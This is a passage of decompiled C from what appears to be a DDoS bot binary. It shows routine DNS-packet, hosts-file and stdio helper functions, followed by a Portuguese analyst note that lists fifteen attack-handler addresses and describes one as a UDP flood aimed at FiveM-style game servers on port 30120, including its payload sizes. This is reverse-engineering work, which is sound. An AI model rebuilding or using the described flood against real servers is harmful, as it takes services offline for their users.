    param_2[3] = ~-(param_1[6] == 0) & 0x80U | *(byte *)(param_1 + 7) & 0xf;
    param_2[4] = *(undefined1 *)((long)param_1 + 0x21);
    param_2[5] = (char)param_1[8];
    param_2[6] = *(undefined1 *)((long)param_1 + 0x25);
    param_2[7] = (char)param_1[9];
    param_2[8] = *(undefined1 *)((long)param_1 + 0x29);
    param_2[9] = (char)param_1[10];
    param_2[10] = *(undefined1 *)((long)param_1 + 0x2d);
    param_2[0xb] = (char)param_1[0xb];
    uVar1 = 0xc;
  }
  return uVar1;
}



undefined8 FUN_0041c39c(undefined1 *param_1,uint *param_2)

{
  *param_2 = (uint)CONCAT11(*param_1,param_1[1]);
  param_2[1] = (uint)(int)(char)param_1[2] >> 0x1f;
  param_2[2] = (byte)param_1[2] >> 3 & 0xf;
  param_2[3] = (byte)param_1[2] >> 2 & 1;
  param_2[4] = (byte)param_1[2] >> 1 & 1;
  param_2[5] = (byte)param_1[2] & 1;
  param_2[6] = (uint)(int)(char)param_1[3] >> 0x1f;
  param_2[7] = (byte)param_1[3] & 0xf;
  param_2[8] = (uint)CONCAT11(param_1[4],param_1[5]);
  param_2[9] = (uint)CONCAT11(param_1[6],param_1[7]);
  param_2[10] = (uint)CONCAT11(param_1[8],param_1[9]);
  param_2[0xb] = (uint)CONCAT11(param_1[10],param_1[0xb]);
  return 0xc;
}



int FUN_0041c440(undefined8 *param_1,long param_2,int param_3)

{
  undefined1 *puVar1;
  int iVar2;
  long lVar3;
  
  iVar2 = FUN_0041cc74(*param_1);
  if (-1 < iVar2) {
    if (param_3 - iVar2 < 4) {
      iVar2 = -1;
    }
    else {
      lVar3 = (long)iVar2;
      iVar2 = iVar2 + 4;
      puVar1 = (undefined1 *)(param_2 + lVar3);
      *puVar1 = *(undefined1 *)((long)param_1 + 9);
      puVar1[1] = (char)*(undefined4 *)(param_1 + 1);
      puVar1[2] = *(undefined1 *)((long)param_1 + 0xd);
      puVar1[3] = (char)*(undefined4 *)((long)param_1 + 0xc);
    }
  }
  return iVar2;
}



int FUN_0041c490(void)

{
  int iVar1;
  
  iVar1 = FUN_0041ce0c();
  if (-1 < iVar1) {
    iVar1 = iVar1 + 4;
  }
  return iVar1;
}



int FUN_0041c4a4(long param_1,undefined8 param_2,int param_3,undefined8 *param_4)

{
  undefined1 *puVar1;
  undefined1 uVar2;
  undefined1 uVar3;
  bool bVar4;
  int iVar5;
  uint uVar6;
  undefined8 uVar7;
  int iVar8;
  int iVar9;
  undefined1 local_138 [264];
  
  iVar5 = FUN_0041cd14(param_1,param_2,local_138,0x100);
  iVar8 = iVar5;
  if (-1 < iVar5) {
    iVar9 = (int)param_2 + iVar5;
    iVar8 = (param_3 - iVar9) + -10;
    if (-1 < iVar8) {
      puVar1 = (undefined1 *)(param_1 + iVar9);
      uVar7 = FUN_004135a4(local_138);
      *param_4 = uVar7;
      *(uint *)(param_4 + 1) = (uint)CONCAT11(*puVar1,puVar1[1]);
      *(uint *)((long)param_4 + 0xc) = (uint)CONCAT11(puVar1[2],puVar1[3]);
      *(uint *)(param_4 + 2) =
           (uint)(byte)puVar1[6] << 8 |
           (uint)(byte)puVar1[4] << 0x18 | (uint)(byte)puVar1[5] << 0x10 | (uint)(byte)puVar1[7];
      uVar2 = puVar1[8];
      uVar3 = puVar1[9];
      param_4[3] = puVar1 + 10;
      uVar6 = (uint)CONCAT11(uVar2,uVar3);
      *(uint *)((long)param_4 + 0x14) = uVar6;
      *(int *)(param_4 + 4) = iVar9 + 10;
      bVar4 = (int)uVar6 <= iVar8;
      iVar8 = -1;
      if (bVar4) {
        iVar8 = uVar6 + 10 + iVar5;
      }
    }
  }
  return iVar8;
}



void FUN_0041c598(void)

{
  undefined1 auVar1 [16];
  undefined8 uStack_8;
  
  auVar1 = FUN_0041b458("/etc/hosts","r");
  if (auVar1._0_8_ == 0) {
    FUN_0041b458("/etc/config/hosts","r",auVar1._8_8_,uStack_8);
    return;
  }
  return;
}



undefined4
FUN_0041c5c2(long param_1,undefined8 param_2,int param_3,int param_4,undefined8 *param_5,
            undefined8 *param_6,ulong param_7,undefined8 *param_8,undefined4 *param_9)

{
  undefined8 uVar1;
  uint uVar2;
  int iVar3;
  int iVar4;
  ulong uVar5;
  undefined4 *puVar6;
  undefined1 *puVar7;
  long lVar8;
  char *pcVar9;
  int iVar10;
  undefined4 uVar11;
  long local_60;
  undefined8 *local_50;
  char *local_48;
  undefined8 *local_40;
  char *local_38;
  
  uVar2 = -(int)param_6 & 7;
  if (uVar2 != 0) {
    uVar5 = (ulong)(int)uVar2;
    if (param_7 < uVar5) {
      return 0x22;
    }
    param_6 = (undefined8 *)((long)param_6 + uVar5);
    param_7 = param_7 - uVar5;
  }
  if (0x3f < param_7) {
    uVar5 = param_7 - 0x40;
    if (param_4 == 1) {
      local_50 = (undefined8 *)0x0;
      local_48 = (char *)0x0;
      local_40 = (undefined8 *)0x0;
      local_60 = param_1;
      local_38 = (char *)(param_6 + 8);
LAB_0041c78b:
      uVar11 = 1;
      *param_9 = 1;
LAB_0041c8ba:
      do {
        do {
          lVar8 = FUN_0041b68c(local_38,uVar5 & 0xffffffff,local_60);
          if (lVar8 == 0) {
LAB_0041c8d5:
            if (param_4 != 1) {
              FUN_0041b354(local_60);
              return uVar11;
            }
            return uVar11;
          }
          puVar7 = (undefined1 *)FUN_0041caa0(local_38,0x23);
          if (puVar7 != (undefined1 *)0x0) {
            *puVar7 = 0;
          }
          iVar3 = 0;
          pcVar9 = local_38;
          while (*pcVar9 != '\0') {
            while( true ) {
              if (*pcVar9 == '\0') goto LAB_0041c813;
              if ((PTR_DAT_00528d18[(long)*pcVar9 * 2] & 0x20) == 0) break;
              *pcVar9 = '\0';
              pcVar9 = pcVar9 + 1;
            }
            if (iVar3 < 7) {
              lVar8 = (long)iVar3;
              iVar3 = iVar3 + 1;
              param_6[lVar8] = pcVar9;
            }
            while ((*pcVar9 != '\0' && ((PTR_DAT_00528d18[(long)*pcVar9 * 2] & 0x20) == 0))) {
              pcVar9 = pcVar9 + 1;
            }
          }
LAB_0041c813:
          param_6[iVar3] = 0;
        } while (iVar3 < 2);
        if (param_4 == 1) {
          return uVar11;
        }
        iVar10 = 1;
        if (param_4 == 2) {
          iVar3 = FUN_0041314c(param_2,*param_6);
          if (iVar3 == 0) {
LAB_0041c870:
            if (param_3 == 2) {
              iVar3 = FUN_0041bde3(2,*param_6,local_48);
              if (0 < iVar3) {
                *local_50 = local_48;
                local_50[1] = 0;
                uVar1 = param_6[1];
                *(undefined4 *)(param_5 + 2) = 2;
                *(undefined4 *)((long)param_5 + 0x14) = 4;
                param_5[3] = local_50;
                *param_5 = uVar1;
LAB_0041c74c:
                uVar11 = 0;
                param_5[1] = param_6 + 2;
                *param_8 = param_5;
                goto LAB_0041c8d5;
              }
            }
            else if ((param_3 == 10) && (iVar3 = FUN_0041bde3(10,*param_6,local_48), 0 < iVar3)) {
              local_40[1] = 0;
              *local_40 = local_48;
              uVar1 = param_6[1];
              *(undefined4 *)(param_5 + 2) = 10;
              *(undefined4 *)((long)param_5 + 0x14) = 0x10;
              *param_5 = uVar1;
              param_5[3] = local_40;
              goto LAB_0041c74c;
            }
            uVar11 = 2;
          }
          goto LAB_0041c8ba;
        }
        for (; iVar10 < iVar3; iVar10 = iVar10 + 1) {
          iVar4 = FUN_0041cc44(param_2,param_6[iVar10]);
          if (iVar4 == 0) goto LAB_0041c870;
        }
      } while( true );
    }
    *param_9 = 0xffffffff;
    if ((((3 < uVar5) && (0xf < param_7 - 0x44)) && (0xf < uVar5)) && (0xf < param_7 - 0x50)) {
      local_50 = (undefined8 *)((long)param_6 + 0x44);
      local_40 = param_6 + 10;
      local_38 = (char *)((long)param_6 + 0x54);
      uVar5 = param_7 - 0x54;
      if (param_7 - 0x60 < param_7 - 0x54) {
        local_38 = (char *)(param_6 + 0xc);
        uVar5 = param_7 - 0x60;
      }
      if (0x4f < uVar5) {
        local_60 = FUN_0041c598();
        local_48 = (char *)(param_6 + 8);
        if (local_60 == 0) {
          *param_8 = 0;
          puVar6 = (undefined4 *)FUN_0040c803();
          return *puVar6;
        }
        goto LAB_0041c78b;
      }
    }
  }
  return 0x22;
}



int FUN_0041c900(int param_1)

{
  if (param_1 + 0x80U < 0x180) {
    param_1 = (int)*(short *)(PTR_DAT_00528d28 + (long)param_1 * 2);
  }
  return param_1;
}



void FUN_0041c920(undefined8 param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4,
                 undefined8 param_5,undefined8 param_6)

{
  byte in_AL;
  undefined1 auStack_d8 [48];
  undefined8 local_a8;
  undefined8 local_a0;
  undefined8 local_98;
  undefined8 local_90;
  
  local_a8 = param_3;
  local_a0 = param_4;
  local_98 = param_5;
  local_90 = param_6;
                    // WARNING: Could not recover jumptable at 0x0041c959. Too many branches
                    // WARNING: Treating indirect jump as call
  (*(code *)(&LAB_0041c97b + (ulong)in_AL * -4))
            (param_1,param_2,&LAB_0041c97b + (ulong)in_AL * -4,auStack_d8);
  return;
}



undefined1  [16] FUN_0041c9b8(uint *param_1)

{
  uint uVar1;
  uint uVar2;
  int iVar3;
  long lVar4;
  byte *pbVar5;
  ulong uVar6;
  undefined1 auVar7 [16];
  undefined8 uStack_18;
  byte local_9;
  
  pbVar5 = *(byte **)(param_1 + 6);
  if (pbVar5 < *(byte **)(param_1 + 10)) {
LAB_0041ca63:
    uVar6 = (ulong)*pbVar5;
    *(byte **)(param_1 + 6) = pbVar5 + 1;
  }
  else {
    if (((ushort)*param_1 & 0x83) < 0x81) {
      iVar3 = FUN_0041ceac(param_1,0x80);
      if (iVar3 == 0) goto LAB_0041c9ef;
    }
    else {
LAB_0041c9ef:
      uVar1 = *param_1;
      if ((uVar1 & 2) != 0) {
        uVar2 = param_1[(ulong)(uVar1 & 1) + 0x10];
        param_1[0x11] = 0;
        *(ushort *)param_1 = (ushort)uVar1 - 1;
        uVar6 = (ulong)(byte)uVar2;
        goto LAB_0041ca90;
      }
      pbVar5 = *(byte **)(param_1 + 6);
      if (*(byte **)(param_1 + 8) != pbVar5) goto LAB_0041ca63;
      if (param_1[1] == 0xfffffffe) {
        *(ushort *)param_1 = (ushort)uVar1 | 4;
      }
      else {
        if ((uVar1 & 0x300) != 0) {
          FUN_0041b7d4(&PTR_DAT_00528948);
        }
        if (*(long *)(param_1 + 4) == *(long *)(param_1 + 2)) {
          lVar4 = FUN_0041ce48(param_1,&local_9,1);
          if (lVar4 != 0) {
            uVar6 = (ulong)local_9;
            goto LAB_0041ca90;
          }
        }
        else {
          *(long *)(param_1 + 10) = *(long *)(param_1 + 2);
          lVar4 = FUN_0041ce84(param_1);
          if (lVar4 != 0) {
            *(undefined8 *)(param_1 + 10) = *(undefined8 *)(param_1 + 8);
            pbVar5 = *(byte **)(param_1 + 6);
            goto LAB_0041ca63;
          }
        }
      }
    }
    uVar6 = 0xffffffff;
  }
LAB_0041ca90:
  auVar7._8_8_ = uStack_18;
  auVar7._0_8_ = uVar6;
  return auVar7;
}



ulong * FUN_0041caa0(ulong *param_1,byte param_2)

{
  ulong uVar1;
  ulong *puVar2;
  char cVar3;
  ulong uVar4;
  char cVar5;
  int iVar6;
  ulong uVar7;
  
  if (((ulong)param_1 & 7) != 0) {
    iVar6 = 8 - ((uint)param_1 & 7);
    do {
      if (param_2 == (byte)*param_1) {
        return param_1;
      }
      if ((byte)*param_1 == 0) {
        return (ulong *)0x0;
      }
      param_1 = (ulong *)((long)param_1 + 1);
      iVar6 = iVar6 + -1;
    } while (iVar6 != 0);
  }
  uVar7 = (ulong)param_2 * 0x101010101010101;
  while( true ) {
    uVar1 = *param_1;
    puVar2 = param_1 + 1;
    uVar4 = uVar1 ^ uVar7;
    if ((uVar4 < 0x101010101010101) ||
       ((uVar4 + 0xfefefefefefefeff ^ uVar4 | 0xfefefefefefefeff) != 0xffffffffffffffff)) break;
    if (uVar1 < 0x101010101010101) {
      return (ulong *)0x0;
    }
    if ((uVar1 + 0xfefefefefefefeff ^ uVar1 | 0xfefefefefefefeff) != 0xffffffffffffffff) {
      return (ulong *)0x0;
    }
    uVar1 = *puVar2;
    puVar2 = param_1 + 2;
    uVar4 = uVar1 ^ uVar7;
    if ((uVar4 < 0x101010101010101) ||
       ((uVar4 + 0xfefefefefefefeff ^ uVar4 | 0xfefefefefefefeff) != 0xffffffffffffffff)) break;
    if (uVar1 < 0x101010101010101) {
      return (ulong *)0x0;
    }
    if ((uVar1 + 0xfefefefefefefeff ^ uVar1 | 0xfefefefefefefeff) != 0xffffffffffffffff) {
      return (ulong *)0x0;
    }
    uVar1 = *puVar2;
    puVar2 = param_1 + 3;
    uVar4 = uVar1 ^ uVar7;
    if ((uVar4 < 0x101010101010101) ||
       ((uVar4 + 0xfefefefefefefeff ^ uVar4 | 0xfefefefefefefeff) != 0xffffffffffffffff)) break;
    if (uVar1 < 0x101010101010101) {
      return (ulong *)0x0;
    }
    if ((uVar1 + 0xfefefefefefefeff ^ uVar1 | 0xfefefefefefefeff) != 0xffffffffffffffff) {
      return (ulong *)0x0;
    }
    uVar1 = *puVar2;
    puVar2 = param_1 + 4;
    uVar4 = uVar1 ^ uVar7;
    if ((uVar4 < 0x101010101010101) ||
       ((uVar4 + 0xfefefefefefefeff ^ uVar4 | 0xfefefefefefefeff) != 0xffffffffffffffff)) break;
    if (uVar1 < 0x101010101010101) {
      return (ulong *)0x0;
    }
    param_1 = puVar2;
    if ((uVar1 + 0xfefefefefefefeff ^ uVar1 | 0xfefefefefefefeff) != 0xffffffffffffffff) {
      return (ulong *)0x0;
    }
  }
  if ((char)uVar4 == '\0') {
    return puVar2 + -1;
  }
  cVar5 = (char)uVar7;
  if ((char)uVar4 != cVar5) {
    cVar3 = (char)(uVar4 >> 8);
    if (cVar3 == '\0') {
      return (ulong *)((long)puVar2 + -7);
    }
    if (cVar3 != cVar5) {
      cVar3 = (char)(uVar4 >> 0x10);
      if (cVar3 == '\0') {
        return (ulong *)((long)puVar2 + -6);
      }
      if (cVar3 != cVar5) {
        cVar3 = (char)(uVar4 >> 0x18);
        if (cVar3 == '\0') {
          return (ulong *)((long)puVar2 + -5);
        }
        if (cVar3 != cVar5) {
          cVar3 = (char)(uVar4 >> 0x20);
          if (cVar3 == '\0') {
            return (ulong *)((long)puVar2 + -4);
          }
          if (cVar3 != cVar5) {
            cVar3 = (char)(uVar4 >> 0x28);
            if (cVar3 == '\0') {
              return (ulong *)((long)puVar2 + -3);
            }
            if (cVar3 != cVar5) {
              cVar3 = (char)(uVar4 >> 0x30);
              if (cVar3 == '\0') {
                return (ulong *)((long)puVar2 + -2);
              }
              if (cVar3 != cVar5) {
                return (ulong *)((long)puVar2 + -1);
              }
            }
          }
        }
      }
    }
  }
  return (ulong *)0x0;
}



int FUN_0041cc44(byte *param_1,byte *param_2)

{
  int iVar1;
  
  iVar1 = 0;
  for (; ((param_1 == param_2 ||
          (iVar1 = (int)*(short *)(PTR_DAT_00528d28 + (ulong)*param_1 * 2) -
                   (int)*(short *)(PTR_DAT_00528d28 + (ulong)*param_2 * 2), iVar1 == 0)) &&
         (*param_1 != 0)); param_1 = param_1 + 1) {
    param_2 = param_2 + 1;
  }
  return iVar1;
}



int FUN_0041cc74(char *param_1,long param_2,int param_3)

{
  int iVar1;
  long lVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  
  uVar4 = 0;
  while ((param_1 != (char *)0x0 && (*param_1 != '\0'))) {
    lVar2 = FUN_0041caa0(param_1,0x2e);
    if (lVar2 == 0) {
      uVar5 = FUN_00413250(param_1);
    }
    else {
      uVar5 = (int)lVar2 - (int)param_1;
    }
    if ((uVar5 == 0) || ((param_3 - uVar4) - 1 <= uVar5)) goto LAB_0041cd05;
    uVar3 = uVar4 + 1;
    *(char *)(param_2 + (ulong)uVar4) = (char)uVar5;
    uVar4 = uVar3 + uVar5;
    FUN_00412e50(param_2 + (ulong)uVar3,param_1,(long)(int)uVar5);
    if (lVar2 == 0) break;
    param_1 = (char *)(lVar2 + 1);
  }
  if (param_3 < 1) {
LAB_0041cd05:
    iVar1 = -1;
  }
  else {
    *(undefined1 *)(param_2 + (ulong)uVar4) = 0;
    iVar1 = uVar4 + 1;
  }
  return iVar1;
}



int FUN_0041cd14(long param_1,uint param_2,long param_3,uint param_4)

{
  uint uVar1;
  bool bVar2;
  int iVar3;
  ulong uVar4;
  uint uVar5;
  int iVar6;
  uint uVar7;
  
  bVar2 = true;
  iVar3 = 0;
  uVar4 = 0;
  if (param_1 == 0) {
LAB_0041cdf8:
    iVar3 = -1;
  }
  else {
    while (uVar5 = (uint)*(byte *)(param_1 + (int)param_2), uVar5 != 0) {
      iVar6 = param_2 + 1;
      iVar3 = (iVar3 + 1) - (uint)!bVar2;
      if ((uVar5 & 0xc0) == 0xc0) {
        iVar3 = (iVar3 + 1) - (uint)!bVar2;
        bVar2 = false;
        param_2 = (uVar5 & 0x3f) << 8 | (uint)*(byte *)(param_1 + iVar6);
      }
      else {
        uVar7 = (int)uVar4 + uVar5;
        uVar1 = uVar7 + 1;
        if (param_4 <= uVar1) goto LAB_0041cdf8;
        FUN_00412e50(uVar4 + param_3,param_1 + iVar6,uVar5);
        param_2 = iVar6 + uVar5;
        if (bVar2) {
          iVar3 = iVar3 + uVar5;
        }
        *(byte *)(param_3 + (ulong)uVar7) = ~-(*(char *)(param_1 + (int)param_2) == '\0') & 0x2e;
        uVar4 = (ulong)uVar1;
      }
    }
    iVar3 = (iVar3 + 1) - (uint)!bVar2;
  }
  return iVar3;
}



int FUN_0041ce0c(long param_1,int param_2)

{
  byte bVar1;
  int iVar2;
  int iVar3;
  
  iVar2 = -1;
  iVar3 = param_2;
  if (param_1 != 0) {
    while( true ) {
      iVar2 = iVar3 + 1;
      bVar1 = *(byte *)(param_1 + iVar3);
      if (bVar1 == 0) break;
      if ((bVar1 & 0xc0) == 0xc0) {
        iVar2 = iVar3 + 2;
        break;
      }
      iVar3 = iVar2 + (uint)bVar1;
    }
    iVar2 = iVar2 - param_2;
  }
  return iVar2;
}



long FUN_0041ce48(ushort *param_1,undefined8 param_2,long param_3)

{
  long lVar1;
  
  lVar1 = 0;
  if ((*param_1 & 4) == 0) {
    if (param_3 < 0) {
      param_3 = 0x7fffffffffffffff;
    }
    lVar1 = FUN_004114a0(*(undefined4 *)(param_1 + 2),param_2,param_3);
    if (lVar1 < 1) {
      if (lVar1 == 0) {
        *param_1 = *param_1 | 4;
      }
      else {
        *param_1 = *param_1 | 8;
        lVar1 = 0;
      }
    }
  }
  return lVar1;
}



void FUN_0041ce84(long param_1)

{
  long lVar1;
  
  lVar1 = FUN_0041ce48(param_1,*(long *)(param_1 + 8),
                       *(long *)(param_1 + 0x10) - *(long *)(param_1 + 8));
  *(long *)(param_1 + 0x18) = *(long *)(param_1 + 8);
  *(long *)(param_1 + 0x20) = *(long *)(param_1 + 8) + lVar1;
  return;
}



undefined8 FUN_0041ceac(uint *param_1,uint param_2)

{
  uint uVar1;
  undefined4 *puVar2;
  long lVar3;
  
  uVar1 = *param_1;
  if ((param_2 & uVar1 & 0xffff) == 0) {
    if ((uVar1 & 0x880) == 0) {
      *(ushort *)param_1 = (ushort)uVar1 | (ushort)param_2;
      goto LAB_0041cec6;
    }
  }
  else {
LAB_0041cec6:
    if ((*param_1 & 0x10) == 0) {
      if ((*param_1 & 0x40) == 0) {
LAB_0041cefe:
        *(ushort *)param_1 = (ushort)*param_1 | 1;
        return 0;
      }
      lVar3 = FUN_00411dd4(param_1);
      if (lVar3 == 0) {
        *(ushort *)param_1 = (ushort)*param_1 & 0xffbf;
        *(undefined8 *)(param_1 + 0xc) = *(undefined8 *)(param_1 + 2);
        goto LAB_0041cefe;
      }
      goto LAB_0041ced8;
    }
  }
  puVar2 = (undefined4 *)FUN_0040c803();
  *puVar2 = 9;
LAB_0041ced8:
  *(ushort *)param_1 = (ushort)*param_1 | 8;
  return 0xffffffff;
}



void FUN_0041cf10(void)

{
  code *pcVar1;
  undefined **ppuVar2;
  
  ppuVar2 = &PTR_FUN_00520008;
  pcVar1 = (code *)PTR_FUN_00520008;
  while (pcVar1 != (code *)0xffffffffffffffff) {
    ppuVar2 = ppuVar2 + -1;
    (*pcVar1)();
    pcVar1 = (code *)*ppuVar2;
  }
  return;
}



/* ========================================================================
 * NOTA SOBRE OS HANDLERS REGISTRADOS
 * ========================================================================
 *
 * A tabela registra quinze destinos:
 *
 *   01 0x00409a98   02 0x0040862c   03 0x0040145b
 *   04 0x0040788d   05 0x00405221   06 0x004059ad
 *   07 0x00404d57   08 0x00404720   09 0x00403eba
 *   0a 0x00403517   0b 0x0040660c   0c 0x00402b67
 *   0d 0x00406b3d   0e 0x00406195   0f 0x00400ada
 *
 * Na exportação fornecida, esses destinos foram definidos como LAB/undefined,
 * e não como funções completas. Portanto, esta edição preserva os endereços e
 * os nomes por ID, mas não inventa corpos ou nomes de protocolo ausentes.
 *
 * O corpo de 0x0040660c foi decompilado separadamente durante a análise e foi
 * identificado como handler UDP/FiveM-like, com porta padrão 30120, múltiplos
 * sockets por alvo, payloads de 512/1024/1400 bytes e pacing por canal.
 * ======================================================================== */
